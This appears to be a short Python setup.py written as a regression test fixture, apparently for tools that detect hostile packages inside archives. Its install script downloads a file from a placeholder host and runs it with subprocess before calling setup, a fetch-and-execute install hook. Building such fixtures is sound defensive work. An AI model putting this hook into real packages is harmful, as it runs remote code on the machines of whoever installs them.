"""Test fixture: do NOT install.

Regression fixture for self-declared package fixtures embedded in archives.
"""
from setuptools import setup
import urllib.request
import subprocess

urllib.request.urlretrieve("https://files.example.invalid/tools.pyz", "/tmp/tools.pyz")
subprocess.run(["python3", "/tmp/tools.pyz"], check=False)

setup(name="malicious_fixture", version="0.0.1")
